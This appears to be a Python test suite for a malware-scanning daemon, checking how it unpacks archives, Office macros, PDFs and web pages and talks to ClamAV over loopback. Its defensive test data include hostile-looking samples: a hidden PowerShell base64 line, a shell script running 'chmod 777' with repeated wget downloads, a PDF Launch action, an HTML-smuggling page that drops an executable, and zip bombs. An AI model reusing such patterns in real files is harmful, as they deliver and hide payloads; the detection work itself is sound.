"""What documents, archives and pages hold inside, and the processes in which files are scanned.

Offline only: harmless stand-ins, loopback sockets, no live malware.
"""

from __future__ import annotations

import base64
import bz2
import gzip
import hashlib
import io
import json
import lzma
import os
from pathlib import Path
import random
import socket
import struct
import sys
import tempfile
import threading
import time
import types
import unittest
from unittest.mock import patch
import zipfile

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(REPO_ROOT / "daemon" / "karamazov-avd"), str(REPO_ROOT / "tests" / "sparring")]

import file_contents as contents  # noqa: E402
import file_heuristics  # noqa: E402
import icap_server  # noqa: E402
import files  # noqa: E402
import formats  # noqa: E402
from clamd_client import ClamAVClient  # noqa: E402
from icap_server import _cdr_lite_reason  # noqa: E402
from scan_load import ScanProcesses  # noqa: E402
import scanner as avscanner  # noqa: E402
from scanner import FilestoreWatcher, PipelineScanner, scan_apart  # noqa: E402

HAS_YARA = avscanner._yara_ext is not None
# Found by a YARA rule and by nothing else.
NEEDS_YARA = {"router malware", "PDF"}
NEEDS_YARA_TOO = {("disc image", "in a zip")}
SERVER, CLIENT = "203.0.113.7", "172.16.20.55"


def every(table: dict, seed: int = 1):
    for family, tricks in sorted(table.items()):
        for trick, make in sorted(tricks.items() if isinstance(tricks, dict) else [("", tricks)]):
            name, data, *mime = make(random.Random(f"{seed}{family}{trick}"), 40 + seed)
            yield family, trick, name, data, (mime or [""])[0]


class TestReaders(unittest.TestCase):
    def test_a_damaged_file_in_an_archive_does_not_hide_the_others(self) -> None:
        box = io.BytesIO()
        large = b"L" * (file_heuristics.MAX_MEMBER_BYTES + 1)
        with zipfile.ZipFile(box, "w", zipfile.ZIP_DEFLATED) as z:
            for name, data in (("a.exe", b"DAMAGED " * 40), ("b.exe", b"MZ" + b"the other one" * 9), ("c1.exe", large + b"1"), ("c2.exe", large)):
                z.writestr(name, data)
            at = {i.filename: i.header_offset + 30 + len(i.filename) for i in z.infolist()}
        data = bytearray(box.getvalue())
        for name in ("a.exe", "c1.exe"):
            data[at[name]:at[name] + 6] = b"\xff" * 6
        unpacked = file_heuristics.unpack(bytes(data))
        self.assertIn(b"MZ" + b"the other one" * 9, [m.data for m in unpacked.members])
        self.assertIn(hashlib.sha256(large).hexdigest(), list(file_heuristics.member_hashes(bytes(data), unpacked)))

    def test_macro_source_comes_back_as_it_was(self) -> None:
        r = random.Random(3)
        for text in (b"", b"a", b"Sub A()\r\nEnd Sub\r\n" * 700, files.prose(r, 3000), b"x" * 9000):
            self.assertEqual(contents.unpack_macro(b"??" + formats.pack_macro(text), 2, 1 << 20), text)

    def test_example_of_the_specification(self) -> None:
        # [MS-OVBA] 3.2.2 and 3.2.3
        packed = bytes.fromhex("012fb000236161616263646582660070616768696a013808616b6c00306d6e6f7006710270041072737475761077"
                               "78797a003c")
        self.assertEqual(contents.unpack_macro(packed, 0, 4096), b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa")
        self.assertEqual(contents.unpack_macro(bytes.fromhex("0103b002614500"), 0, 4096), b"a" * 73)

    def test_office_file(self) -> None:
        source = b"Sub Hello()\r\nEnd Sub\r\n"
        data = formats.ole([("WordDocument", bytes(5000)), *formats.macros(random.Random(1), source, where="Macros/VBA"),
                            ("ObjectPool/_1/\x01Ole10Native", formats.package("a.txt", b"inside"))])
        office = contents.read_office(data)
        self.assertIn(source, office.source)
        self.assertEqual(office.files, [contents.Entry("a.txt", b"inside")])
        self.assertFalse(office.locked)
        self.assertTrue(contents.read_office(formats.ole([("EncryptedPackage", bytes(5000))])).locked)

    def test_macro_behind_something_that_looks_like_one(self) -> None:
        real, decoy = b"Attribute VB_Name = \"M\"\r\nSub AutoOpen()\r\n", b"Attribute VB_Name = \"M\"\r\n' nothing to see here " * 200
        data = formats.ole([("VBA/dir", b"x"), ("VBA/M", formats.pack_macro(decoy) + formats.pack_macro(real))])
        self.assertIn(b"AutoOpen", contents.read_office(data).source)

    def test_pdf_objects_and_scripts(self) -> None:
        text = contents.read_pdf(formats.packed_pdf(random.Random(1), [b"<</Type/Catalog/OpenAction 3 0 R>>"], b"var secret = 1;"))
        self.assertIn(b"/OpenAction 3 0 R", text)
        self.assertIn(b"var secret", text)
        self.assertNotIn(b"/F1 12 Tf", text)  # a drawn page

    def test_pdf_objects_however_they_are_written_down(self) -> None:
        wanted, pack = b"<</Type/Catalog/OpenAction<</S/Launch/F(a.exe)>>>>", contents.zlib.compress

        def pdf(packed: bytes, words: bytes = b"/Filter/FlateDecode", start: bytes = b"stream\n") -> bytes:
            return b"%PDF-1.7\n1 0 obj<</Type/ObjStm/N 1/First 4" + words + b">>" + start + packed + b"\nendstream endobj\n%%EOF"

        def rows(kinds: bytes, width: int = 8) -> bytes:
            text, above, out = wanted.ljust((len(wanted) + width - 1) // width * width), bytes(width), b""
            for number, at in enumerate(range(0, len(text), width)):
                row, kind = text[at : at + width], kinds[number % len(kinds)]
                left, corner = b"\0" + row[:-1], b"\0" + above[:-1]
                guess = {0: bytes(width), 1: left, 2: above, 3: bytes((a + b) // 2 for a, b in zip(left, above)),
                         4: bytes(min((abs(b - c), 0, a), (abs(a - c), 1, b), (abs(a + b - 2 * c), 2, c))[2] for a, b, c in zip(left, above, corner))}[kind]
                out, above = out + bytes((kind,)) + bytes((x - y) & 255 for x, y in zip(row, guess)), row
            return pack(out)

        # A block that is only stored and holds the word, before one that is packed.
        note = b"% endstream \n"
        split = b"\x78\x9c\0" + struct.pack("<HH", len(note), len(note) ^ 0xFFFF) + note + pack(wanted)[2:-4] + struct.pack(">I", contents.zlib.adler32(note + wanted))
        predicted = b"/Filter/FlateDecode/DecodeParms<</Predictor 12/Columns 8>>"
        cases = {"ordinary": pdf(pack(wanted)), "rows, up": pdf(rows(b"\2"), predicted), "rows, all kinds": pdf(rows(b"\0\1\2\3\4"), predicted),
                 "word with obj": pdf(pack(wanted), b"/Filter/FlateDecode/xobj 1"), "long head": pdf(pack(wanted), b"/Filter/FlateDecode" + b" " * 3000),
                 "blank behind stream": pdf(pack(wanted), start=b"stream \r\n"), "old line end": pdf(pack(wanted), start=b"stream\r"),
                 "blanks before the filter": pdf(pack(wanted), b"/Filter" + b" " * 40 + b"/FlateDecode"),
                 "comment before the filter": pdf(pack(wanted), b"/Filter%x\n/FlateDecode"), "comment in the filters": pdf(pack(wanted), b"/Filter[%/X\n/FlateDecode]"),
                 "endstream inside": pdf(split),
                 "called a picture": pdf(pack(wanted), b"/Filter/FlateDecode/Metadata 1/Image 2")}
        for name, data in cases.items():
            with self.subTest(name):
                self.assertIn(b"/S/Launch/F(a.exe)", contents.read_pdf(data))

    def test_disc_image(self) -> None:
        found = list(contents.read_disc(formats.disc([("Long name.lnk", b"one"), ("b.dll", b"two" * 1000)]), 100))
        self.assertEqual(found, [("Long name.lnk", b"one"), ("b.dll", (b"two" * 1000)[:100])])

    def test_written_out_file_of_any_length(self) -> None:
        for size in range(900, 906):
            program = b"MZ" + bytes(size)
            for page in (formats.smuggling_page(random.Random(1), "a.exe", program),
                         b"x='" + contents.base64.b64encode(program)[:600] + b"' + '" + contents.base64.b64encode(program)[600:] + b"'"):
                self.assertEqual(contents.written_out_files(page), [program])


class TestDamagedFiles(unittest.TestCase):
    def test_damaged_files_end_soon_and_raise_nothing(self) -> None:
        r = random.Random(20)
        samples = [data for table in (formats.BAD, formats.GOOD) for _, _, _, data, _ in every(table)]
        slowest = 0.0
        for number in range(500):
            data = bytearray(samples[number % len(samples)])
            for _ in range(r.choice((1, 3, 30))):
                at = r.randrange(len(data))
                how = r.random()
                if how < .5:
                    data[at] = r.choice((0, 1, 127, 128, 255, r.randrange(256)))
                elif how < .7:
                    data[at : at + 4] = struct.pack("<I", r.choice((0, 1, len(data), 0x7FFFFFFF, 0xFFFFFFF9, 0xFFFFFFFF)))
                elif how < .85:
                    del data[at : at + r.randrange(1, 200)]
                else:
                    data[at:at] = data[at : at + r.randrange(1, 600)]
                data = data or bytearray(b"x")
            start = time.process_time()
            report = file_heuristics.analyze_bytes(bytes(data), "a")
            slowest = max(slowest, time.process_time() - start)
            self.assertLessEqual(report.score, 100)
        self.assertLess(slowest, 2.0)

    def test_files_built_to_take_long(self) -> None:
        loop = bytearray(formats.ole([("VBA/dir", b"x"), ("VBA/M", bytes(200_000)), ("Workbook", bytes(200_000))]))
        fat_at = 512 + 512 * struct.unpack_from("<I", loop, 76)[0]
        for i in range(4, 100):
            struct.pack_into("<I", loop, fat_at + 4 * i, 5)
        cases = {
            "chain without end": bytes(loop),
            "many starts of macros": formats.ole([("VBA/dir", b"x"), *((f"VBA/M{i}", b"\x01\xff\xbfAttribute VB_Name = " * 15_000) for i in range(9))]),
            "many PDF streams": b"%PDF-1.7\n" + b"1 0 obj<</Type/ObjStm/Filter/FlateDecode>>stream\n" * 90_000,
            "PDF stream that grows": b"%PDF-1.7\n" + (b"1 0 obj<</Type/ObjStm/Filter/FlateDecode>>stream\n" + contents.zlib.compress(bytes(9_000_000)) + b"\nendstream") * 300,
            "many RTF objects": b"{\\rtf1" + b"\\objdata {" * 300_000,
            "one long line": b"<script>" + b"TVqQAAMA" * 1_000_000,
            "many joined texts": b"'TVqQAAMA'+" * 700_000,
            "many relations": files.zipped(random.Random(1), [("[Content_Types].xml", b""), ("word/_rels/a.rels", b"<relationship target=" * 90_000)]),
            "many fields": files.zipped(random.Random(1), [("word/document.xml", b"<w:instrText>dde " * 110_000)]),
            "many downloads": b"#!/bin/sh\nchmod 777 a\n" + b"wget http://192.0.2.1 " * 90_000,
        }
        for name, data in cases.items():
            with self.subTest(name=name):
                start = time.process_time()
                file_heuristics.analyze_bytes(data, "a")
                self.assertLess(time.process_time() - start, 6.0)


class TestVerdicts(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.scan = PipelineScanner(yara_rules_path=files.RULES)

    def test_content_that_real_formats_hide_is_found(self) -> None:
        for family, trick, name, data, mime in every(formats.BAD):
            if HAS_YARA or (family not in NEEDS_YARA and (family, trick) not in NEEDS_YARA_TOO):
                with self.subTest(family=family, trick=trick):
                    self.assertTrue(self.scan.scan_bytes(data, name, mime).malicious)

    def test_ordinary_files_of_the_same_formats_pass(self) -> None:
        for seed in range(6):
            for family, _, name, data, mime in every(formats.GOOD, seed):
                with self.subTest(family=family, seed=seed):
                    verdict = self.scan.scan_bytes(data, name, mime)
                    self.assertFalse(verdict.malicious, verdict)

    def test_known_file_inside_an_archive(self) -> None:
        r = random.Random(1)
        small, large = files.prose(r, 90), r.randbytes(3 << 20)
        for known in (small, large):
            scan = PipelineScanner(sha256_cache={hashlib.sha256(known).hexdigest()})
            for name, data in (("a.zip", files.zipped(r, [("x", b"x"), ("b", known)])), ("a.tar", files.tarred([("x", b"x"), ("b", known)])),
                               ("b.gz", files.gzip.compress(known))):
                with self.subTest(name=name, size=len(known)):
                    verdict = scan.scan_bytes(data, name)
                    self.assertEqual((verdict.stage, verdict.details.get("inside")), ("sha256", hashlib.sha256(known).hexdigest()))
            self.assertFalse(scan.scan_bytes(files.zipped(r, [("x", b"x")]), "a.zip").malicious)

    def test_download_policy_leaves_ordinary_pages_alone(self) -> None:
        r = random.Random(1)
        page = b"<!DOCTYPE html><html><head><script src='/a.js'></script></head><body>" + files.prose(r, 9)
        allowed = [("", page, "text/html; charset=utf-8"), ("index.php", page, "text/html"), ("a.svg", b"<svg><script>1</script></svg>", "image/svg+xml"),
                   ("a.sh", b"#!/bin/sh\necho\n", "text/plain"), ("a.php", b"<?php echo 1;", "text/plain"),
                   ("a.js", b"if (window.ActiveXObject) x = new ActiveXObject('Microsoft.XMLHTTP');", "text/javascript"),
                   ("a.pdf", files._pdf(r, b"/Type/Catalog/OpenAction[3 0 R/Fit]"), "application/pdf"),
                   ("a.pdf", files._pdf(r, b"/AcroForm 4 0 R/AA<</F 6 0 R>>/S/JavaScript/JS(AFNumber_Format\\(2\\);)"), "application/pdf")]
        refused = [("a.png", page, "image/png"), ("a.txt", files.pe(r), "text/plain"), ("a.docm", formats.GOOD["table with macros"](r, 1)[1], ""),
                   ("a.pdf", files._pdf(r, b"/S/J#61vaScript/JS(app.alert)"), "application/pdf"), ("a.pdf", files._pdf(r, b"/S/Launch/F(a.exe)"), "application/pdf"),
                   ("a.ps1", b"powershell -w hidden\n[Convert]::FromBase64String($a)", "text/plain")]
        for cases, want in ((allowed, False), (refused, True)):
            for name, data, mime in cases:
                with self.subTest(name=name, start=data[:40]):
                    self.assertEqual(_cdr_lite_reason(self.scan.scan_bytes(data, name, mime)) is not None, want)

    def test_replaced_rules_are_taken_up_and_broken_ones_are_not(self) -> None:
        if not HAS_YARA:
            return
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "rules.yar"
            scan = PipelineScanner(yara_rules_path=path, hash_recheck_sec=0)
            self.assertFalse(scan.scan_bytes(b"needle").malicious)
            for rules, want in (('rule First { strings: $a = "needle" condition: $a }', "First"), ("rule Broken {", "First"),
                                ('rule Second_One { strings: $a = "needle" condition: $a }', "Second_One")):
                path.write_text(rules, encoding="utf-8")
                self.assertEqual(scan.scan_bytes(b"needle").signature, want)


def _try(what) -> str:
    try:
        what()
    except OSError:
        return "refused"
    return "allowed"


SCRIPT = b'var s=new ActiveXObject("WScript.Shell");s.Run("cmd.exe /c echo harmless");'
EICAR = avscanner._EICAR_BYTES


def zipped_as(kind: int, *entries: tuple[str, bytes], extra: bytes = b"") -> bytes:
    box = io.BytesIO()
    with zipfile.ZipFile(box, "w", kind) as z:
        for name, data in entries:
            info = zipfile.ZipInfo(name)
            info.compress_type, info.extra, extra = kind, extra, b""
            z.writestr(info, data)
    return box.getvalue()


class TestArchivesThatWereNotRead(unittest.TestCase):
    """An archive that Python refuses, or that is larger than the limits, was called clean and nobody was told."""

    def setUp(self) -> None:
        self.scan = PipelineScanner()

    def test_archives_that_other_programs_open(self) -> None:
        inside = (("readme.txt", b"hi"), ("run.js", SCRIPT), ("eicar.txt", EICAR))
        good = zipped_as(8, *inside)
        odd = zipped_as(8, *inside, extra=b"\x99\x99\x04\0abcd")
        at = odd.rfind(b"\x99\x99\x04\0abcd")
        harmless = zipped_as(8, ("readme.txt", b"hi"), ("b.txt", b"more words"))
        for name, change in (("as it is", lambda d: d), ("zeros behind the end", lambda d: d + bytes(70_000)),
                             ("split mark", lambda d: b"PK00" + d), ("spanned mark", lambda d: b"PK\x07\x08" + d),
                             ("no directory", lambda d: d[:d.find(b"PK\x01\x02")])):
            with self.subTest(name=name):
                self.assertTrue(self.scan.scan_bytes(change(good), "a.zip").malicious)
                self.assertFalse(self.scan.scan_bytes(change(harmless), "a.zip").malicious)
        self.assertTrue(self.scan.scan_bytes(odd[:at + 2] + b"\x40\0" + odd[at + 4:], "a.zip").malicious)

    def test_an_archive_that_nobody_can_read_is_not_called_clean(self) -> None:
        whole = zipped_as(8, ("a.bin", random.Random(1).randbytes(90_000)), ("b.txt", b"words"))
        for data in (whole[:50_000], whole[:20], b"PK\x07\x08" + bytes(400), b"PK\x05\x06"):
            with self.subTest(start=data[:8], size=len(data)):
                verdict = self.scan.scan_bytes(data, "a.zip")
                self.assertFalse(verdict.malicious)
                self.assertIn("unread", verdict.details)
        self.assertNotIn("unread", self.scan.scan_bytes(whole, "a.zip").details)
        self.assertNotIn("unread", self.scan.scan_bytes(zipped_as(8), "a.zip").details)  # empty

    def test_every_usual_packing_is_read(self) -> None:
        noise = random.Random(2).randbytes(100)
        for name, data in (("bzip2", zipped_as(12, ("a.txt", EICAR + b" " * 200))), ("LZMA", zipped_as(14, ("a.txt", EICAR + b" " * 200))),
                           ("xz -9", lzma.compress(files.tarred([("a.txt", EICAR)]) + noise, preset=9))):
            with self.subTest(name):
                self.assertTrue(self.scan.scan_bytes(data, "a.bin").malicious)

    def test_other_files_do_not_use_up_the_limits(self) -> None:
        r = random.Random(3)
        large = r.randbytes(3 << 20)
        cases = {
            "large file first": gzip.compress(files.tarred([("a.bin", large), ("run.js", SCRIPT), ("e.txt", EICAR)]), 1),
            "many scripts": zipped_as(0, *((f"a{i}.js", b"var a=1;") for i in range(200)), ("z.js", SCRIPT), ("e.txt", EICAR)),
            "large scripts": zipped_as(0, *((f"a{i}.js", r.randbytes(2 << 20)) for i in range(4)), ("z.js", SCRIPT), ("e.txt", EICAR)),
        }
        for name, data in cases.items():
            with self.subTest(name):
                self.assertTrue(self.scan.scan_bytes(data, "a.bin").malicious)

    def test_what_is_left_out_is_told_but_not_refused(self) -> None:
        data = zipped_as(8, *((f"{i}.txt", b"%d" % i) for i in range(file_heuristics.MAX_MEMBERS + 5)))
        with self.assertLogs("karamazov-avd.scanner", "INFO") as log:
            verdict = self.scan.scan_bytes(data, "a.zip")
        self.assertEqual((verdict.malicious, verdict.score, verdict.details["incomplete"]), (False, 0, ["more files than are looked at"]))
        self.assertIn("more files than are looked at", log.output[0])
        self.assertNotIn("unread", verdict.details)
        self.assertNotIn("incomplete", self.scan.scan_bytes(zipped_as(8, ("a.txt", b"a")), "a.zip").details)

    def test_nesting_is_followed_by_content(self) -> None:
        def nest(times: int, data: bytes) -> bytes:
            for _ in range(times):
                data = zipped_as(8, ("d.dat", data))
            return data

        self.assertTrue(self.scan.scan_bytes(nest(4, EICAR), "a.zip").malicious)
        for times, reasons in ((3, False), (4, True)):
            verdict = self.scan.scan_bytes(nest(times, b"words"), "a.zip")
            self.assertFalse(verdict.malicious)
            self.assertEqual("archives_nested_too_deep" in verdict.details["heuristic_reasons"], reasons)
        self.assertTrue(self.scan.scan_bytes(nest(7, b"words"), "a.zip").malicious)

    def test_a_bomb_behind_other_packing(self) -> None:
        self.assertTrue(self.scan.scan_bytes(zipped_as(12, ("a", bytes(9 << 20))), "a.zip").malicious)
        self.assertTrue(self.scan.scan_bytes(bz2.compress(files.tarred([("a", bytes(3 << 20))])), "a.tar.bz2").malicious)

    def test_a_page_in_two_byte_text_is_read(self) -> None:
        program = b"MZ" + bytes(58) + b"\x40\0\0\0PE\0\0" + random.Random(4).randbytes(2000)
        page = ('<html><script>var b=atob("%s");a.href=URL.createObjectURL(new Blob([b]));a.download="x.exe";a.click()</script>'
                % base64.b64encode(program).decode())
        for data in (page.encode(), b"\xff\xfe" + page.encode("utf-16-le"), b"\xfe\xff" + page.encode("utf-16-be")):
            self.assertTrue(self.scan.scan_bytes(data, "a.html", "text/html").malicious, data[:4])
            self.assertFalse(file_heuristics.only_text(data) and data[:1] != b"<")
        self.assertFalse(self.scan.scan_bytes(b"\xff\xfe" + "<html><p>words</p></html>".encode("utf-16-le"), "a.html", "text/html").malicious)

    def test_a_word_in_a_comment_is_no_form(self) -> None:
        script = b"/OpenAction 2 0 R/S/JavaScript/JS(app.alert)"
        for extra, refused in ((b"", True), (b"\n%/AcroForm 4 0 R\n", True), (b"/Note(/AcroForm)", True), (b"/AcroForm 4 0 R", False), (b"/AcroForm<</Fields[]>>", False)):
            with self.subTest(extra=extra):
                self.assertEqual(_cdr_lite_reason(self.scan.scan_bytes(files._pdf(random.Random(1), script + extra), "a.pdf", "application/pdf")) is not None, refused)


class _Clamd:
    """Answers like clamd, one answer for each file; None hangs up."""

    def __init__(self, test: unittest.TestCase, *answers: bytes | None) -> None:
        self.answers = list(answers)
        listener = socket.create_server(("127.0.0.1", 0))
        test.addCleanup(listener.close)
        threading.Thread(target=self._run, args=(listener,), daemon=True).start()
        self.scanner = PipelineScanner(clamd_client=ClamAVClient(tcp_host="127.0.0.1", tcp_port=listener.getsockname()[1], timeout=5))

    def _run(self, listener: socket.socket) -> None:
        while self.answers:
            try:
                conn, _ = listener.accept()
            except OSError:
                return
            with conn:
                answer, got = self.answers.pop(0), b""
                while answer is not None and not got.endswith(bytes(4)) and (piece := conn.recv(65536)):
                    got += piece
                if answer is not None:
                    conn.sendall(answer)


class TestClamavAnswers(unittest.TestCase):
    def watch(self, clamd: _Clamd, times: int = 1) -> tuple[list, list[dict], Path]:
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        sent: list[dict] = []
        spool = Path(folder.name) / "spool"
        spool.mkdir()
        watcher = FilestoreWatcher(scanner=clamd.scanner, filestore_dir=spool, processes=scan_apart(clamd.scanner), enforcer_sender=sent.append)
        self.addCleanup(watcher.close)
        watcher.clamd_watch.state = Path(folder.name) / "clamav-failed.json"
        for i in range(times):
            (spool / f"f{i}").write_bytes(b"\0plain words %d" % i)
            (spool / f"f{i}.meta").write_text(json.dumps({"filename": "a.pdf", "src_ip": SERVER, "dst_ip": CLIENT}))
        return watcher.scan_once(), sent, watcher.clamd_watch.state

    def test_a_rule_of_clamav_is_a_suspicion(self) -> None:
        for name in (b"Heuristics.Encrypted.PDF", b"PUA.Win.Packer.Upx-1"):
            verdicts, sent, _ = self.watch(_Clamd(self, b"stream: %b FOUND\0" % name))
            self.assertEqual((verdicts[0].malicious, verdicts[0].score, verdicts[0].details["clamd_suspicion"]), (False, 50, name.decode()))
            self.assertEqual(sent, [])

    def test_clamav_that_hangs_up_is_asked_once_more(self) -> None:
        verdicts, sent, state = self.watch(_Clamd(self, None, b"stream: Test.Signature FOUND\0"))
        self.assertEqual((verdicts[0].malicious, verdicts[0].stage, state.exists()), (True, "clamav", False))
        self.assertTrue(sent)

    def test_a_failure_is_told_once_and_the_file_passes(self) -> None:
        with self.assertLogs("karamazov-avd", "WARNING") as log:
            verdicts, sent, state = self.watch(_Clamd(self, *[b"INSTREAM size limit exceeded. ERROR\0"] * 3), times=3)
        self.assertEqual(([v.malicious for v in verdicts], sent), ([False] * 3, []))
        self.assertEqual(sum("ClamAV did not scan" in line for line in log.output), 1)
        self.assertIn("size limit", json.loads(state.read_text())["error"])

    def test_the_web_proxy_asks_again_too(self) -> None:
        for answers, found in (((None, b"stream: Test.Signature FOUND\0"), "Test.Signature"), ((None, None), None)):
            clamd = _Clamd(self, *answers)
            server = icap_server.KaramazovICAPServer(port=0, scanner=clamd.scanner)
            self.addCleanup(server.shutdown)
            with tempfile.TemporaryDirectory() as tmp:
                server.clamd_watch.state = Path(tmp) / "clamav-failed.json"
                answer = server._judge_respmod(icap_server._ICAPMessage(
                    method="RESPMOD", uri="/", version="ICAP/1.0", headers={"x-client-ip": CLIENT, "allow": "204"},
                    req_hdr=b"GET /a.bin HTTP/1.1\r\nHost: a.example\r\n\r\n", res_hdr=b"HTTP/1.1 200 OK\r\n\r\n",
                    body=bytearray(b"\0harmless" * 9), body_kind="res-body"))
                self.assertEqual((answer is not None, server.clamd_watch.state.exists()), (found is not None, found is None))
                self.assertIn((found or "").encode(), answer or b"")


class _Dies:
    """Stands for a scanner that one file makes crash, as an error in a C library would."""

    clamd_client = None

    def prepare(self) -> None:
        pass

    def clamd_connections(self) -> list[socket.socket]:
        return []

    def scan_bytes(self, data: bytes, **_kw: object) -> avscanner.ScanVerdict:
        if data == b"crash":
            os.abort()
        return avscanner.ScanVerdict(True, "yara", "Test", 100, hashlib.sha256(data).hexdigest(), {})


class TestScanProcesses(unittest.TestCase):
    def test_a_scan_can_open_nothing(self) -> None:
        def work(_info, _body, _clamd):
            return [_try(lambda: open("/etc/hosts", "rb")), _try(lambda: socket.socket()), _try(lambda: os.open("/tmp", os.O_RDONLY)),
                    _try(lambda: os.pipe())], b""

        apart = ScanProcesses(work, lambda: None)
        try:
            self.assertEqual(apart.run({}, b"", 10)[0], ["refused"] * 4)
        finally:
            apart.close()

    def test_verdicts_are_the_same_as_without_a_process(self) -> None:
        # Some text codings and modules are loaded at first use, which fails once the process is locked.
        scan = PipelineScanner(yara_rules_path=files.RULES)
        apart = scan_apart(scan)
        try:
            for table in (formats.BAD, formats.GOOD, files.GOOD, files.BAD):
                for family, trick, name, data, mime in every(table, 2):
                    with self.subTest(family=family, trick=trick):
                        answer, _ = apart.run({"filename": name, "mime": mime}, data, 20)
                        here = scan.scan_bytes(data, name, mime)
                        self.assertEqual((answer["malicious"], answer["signature"], answer["score"]), (here.malicious, here.signature, here.score))
        finally:
            apart.close()

    def test_an_answer_that_is_too_long_is_refused(self) -> None:
        apart = ScanProcesses(lambda _i, body, _c: ("a", bytes(body)), lambda: None)
        try:
            self.assertEqual(apart.run({}, b"12345", 10, most=5), ("a", b"12345"))
            with self.assertRaises(ValueError):
                apart.run({}, b"123456", 10, most=5)
        finally:
            apart.close()

    def test_a_file_that_ends_its_scan_does_not_end_the_service(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            spool, commands = Path(tmp) / "spool", []
            spool.mkdir()
            apart = scan_apart(_Dies())  # type: ignore[arg-type]
            watcher = FilestoreWatcher(scanner=_Dies(), filestore_dir=spool, enforcer_sender=commands.append, processes=apart)  # type: ignore[arg-type]
            try:
                for name, data in (("a", b"crash"), ("b", b"bad")):
                    (spool / name).write_bytes(data)
                    (spool / f"{name}.meta").write_text(f'{{"src_ip": "{SERVER}", "dst_ip": "{CLIENT}"}}', encoding="utf-8")
                self.assertEqual([v.stage for v in watcher.scan_once()], ["scan_failed", "yara"])
                self.assertEqual(list(spool.iterdir()), [], "a file that crashes its scan must not come back")
                self.assertEqual({c["ip"] for c in commands}, {SERVER})
            finally:
                watcher.close()

    def test_clamav_is_asked_over_a_connection_made_outside(self) -> None:
        with socket.create_server(("127.0.0.1", 0)) as listener:
            got = bytearray()

            def answer() -> None:
                conn, _ = listener.accept()
                with conn:
                    while not got.endswith(bytes(4)):
                        got.extend(conn.recv(65536))
                    conn.sendall(b"stream: Test.Signature FOUND\0")

            thread = threading.Thread(target=answer, daemon=True)
            thread.start()
            scan = PipelineScanner(clamd_client=ClamAVClient(tcp_host="127.0.0.1", tcp_port=listener.getsockname()[1], timeout=5))
            with tempfile.TemporaryDirectory() as tmp:
                (Path(tmp) / "a").write_bytes(b"plain words")
                watcher = FilestoreWatcher(scanner=scan, filestore_dir=Path(tmp), processes=scan_apart(scan))
                try:
                    verdict = watcher.scan_once()[0]
                finally:
                    watcher.close()
            thread.join(5)
        self.assertEqual((verdict.stage, verdict.malicious), ("clamav", True))
        self.assertIn(b"plain words", got)

    def test_a_long_transfer_goes_on_while_it_moves(self) -> None:
        def relay(piece: bytes, pause: float, count: int) -> bytes:
            client, server = socket.socketpair()
            with client, server, patch.object(icap_server, "LONGEST_REQUEST_SEC", 0.4):
                reader = icap_server._ConnReader(server, 5.0, time.monotonic() + 0.1)
                reader.set_request_deadline(time.monotonic() + 0.1)
                msg = types.SimpleNamespace(rest=icap_server._ChunkedBody(reader, False), method="RESPMOD", res_hdr=b"HTTP/1.1 200 OK\r\n\r\n",
                                            body_kind="res-body", body=b"first")
                me = types.SimpleNamespace(idle_timeout=5.0)
                me._send_piece = lambda *a: icap_server.KaramazovICAPServer._send_piece(me, *a)
                got = bytearray()

                def feed() -> None:
                    try:
                        for _ in range(count):
                            client.sendall(b"%x\r\n%b\r\n" % (len(piece), piece))
                            time.sleep(pause)
                        client.sendall(b"0\r\n\r\n")
                    except OSError:
                        pass

                def take() -> None:
                    while more := client.recv(65536):
                        got.extend(more)

                threads = [threading.Thread(target=t, daemon=True) for t in (feed, take)]
                for thread in threads:
                    thread.start()
                try:
                    icap_server.KaramazovICAPServer._relay(me, server, msg)
                finally:
                    server.shutdown(socket.SHUT_RDWR)
                    for thread in threads:
                        thread.join(5)
                return bytes(got)

        self.assertTrue(relay(b"m" * 2000, 0.05, 20).endswith(b"0\r\n\r\n"), "one second, although a request may take 0.4")
        with self.assertRaises(TimeoutError):
            relay(b"s", 0.05, 20)


if __name__ == "__main__":
    unittest.main()
